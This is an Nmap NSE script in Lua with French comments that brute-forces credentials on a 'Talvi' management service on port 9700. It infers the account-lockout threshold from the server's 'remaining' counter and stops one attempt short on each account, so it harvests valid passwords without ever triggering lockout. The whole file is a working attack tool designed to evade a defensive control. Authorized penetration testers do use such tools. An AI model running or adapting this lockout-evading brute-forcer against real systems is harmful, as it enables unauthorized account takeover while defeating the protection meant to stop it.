description = [[
Brute-force conscient du verrouillage de compte contre le service de gestion
Talvi (port 9700). Detecte le seuil de lockout via le compteur "remaining"
renvoye par le serveur, puis plafonne les essais a (seuil - 1) par compte pour
recuperer des identifiants valides sans jamais declencher le verrouillage.
]]
author = "Ridgeline"
license = "Same as Nmap--See https://nmap.org/book/man-legal.html"
categories = {"auth", "intrusive"}

-- bibliotheques : socket, selection de port, sortie, chaines, tables, moteur de
-- brute-force et stockage des identifiants
local nmap = require "nmap"
local shortport = require "shortport"
local stdnse = require "stdnse"
local string = require "string"
local table = require "table"
local brute = require "brute"
local creds = require "creds"
local unpwdb = require "unpwdb"

-- le script s'arme uniquement sur le port 9700 / service talvi
portrule = shortport.port_or_service(9700, "talvi")

-- variables partagees entre toutes les tentatives (niveau module)
local lockout_threshold = nil   -- seuil de lockout, deduit du "remaining" serveur
local attempts = {}             -- compteur d'essais par nom d'utilisateur

-- classe Driver : le moteur brute s'en sert pour chaque couple user/pass
local Driver = {}

-- constructeur : cree une instance liee a l'hote et au port
function Driver:new(host, port)
  local o = {host = host, port = port}
  setmetatable(o, self)
  self.__index = self
  return o
end

-- ouvre la connexion TCP vers le service
function Driver:connect()
  self.socket = nmap.new_socket()
  self.socket:set_timeout(5000)
  return self.socket:connect(self.host, self.port)
end

-- teste un couple identifiant / mot de passe
function Driver:login(username, password)
  attempts[username] = attempts[username] or 0

    -- back-off (backoff) avant de franchir le seuil : des qu'on atteint
  -- (seuil - 1) essais sur ce compte, on stop les envois plutot que d'ajouter
  -- un delay/sleep, afin de ne jamais declencher le verrouillage
  if lockout_threshold and attempts[username] >= lockout_threshold - 1 then
    return false, brute.Error:new("Throttled to avoid account lockout")
  end

  -- envoi de la commande d'authentification (protocole en lignes, CRLF)
  self.socket:send("AUTH " .. username .. " " .. password .. "\r\n")
  local status, data = self.socket:receive_lines(3)
  data = data or ""

  -- succes : on range l'identifiant dans le registry et on le signale valide
  if string.find(data, "AUTH%-OK") then
    nmap.registry.talvi = nmap.registry.talvi or {}
    nmap.registry.talvi.cred = username .. ":" .. password
    return true, creds.Account:new(username, password, creds.State.VALID)
  end

  -- compte deja verrouille (ex. run anterieur) : on l'ignore sans casser le
  -- scan, et on force le back-off dessus pour ne plus le solliciter
  if string.find(data, "AUTH%-LOCKED") then
    attempts[username] = lockout_threshold or 5
    return false, brute.Error:new("Account locked - skipping this account")
  end

  -- echec classique : on lit "remaining=N" pour en deduire le seuil
  local remaining = tonumber(string.match(data, "remaining=(%d+)"))
  if remaining then
    attempts[username] = attempts[username] + 1
    lockout_threshold = lockout_threshold or (remaining + attempts[username])
  end

  return false, brute.Error:new("Invalid credentials")
end

-- ferme la connexion
function Driver:disconnect()
  self.socket:close()
  return true
end

-- point d'entree du script
action = function(host, port)
  local engine = brute.Engine:new(Driver, host, port)
  engine:setMaxThreads(1)                 -- un seul thread : compteur fiable
  engine.options.script_name = SCRIPT_NAME
  local status, result = engine:start()

  -- message d'info si on a bien detecte le seuil de lockout
  local msg = nil
  if lockout_threshold then
    msg = "Lockout threshold detected at " .. lockout_threshold .. " attempts, throttling"
  end

  -- le moteur renvoie une table (ou parfois une chaine) : on prefixe le message
  if msg and type(result) == "table" then
    table.insert(result, 1, msg)
  elseif msg and type(result) == "string" then
    result = msg .. "\n" .. result
  end

  return result
end
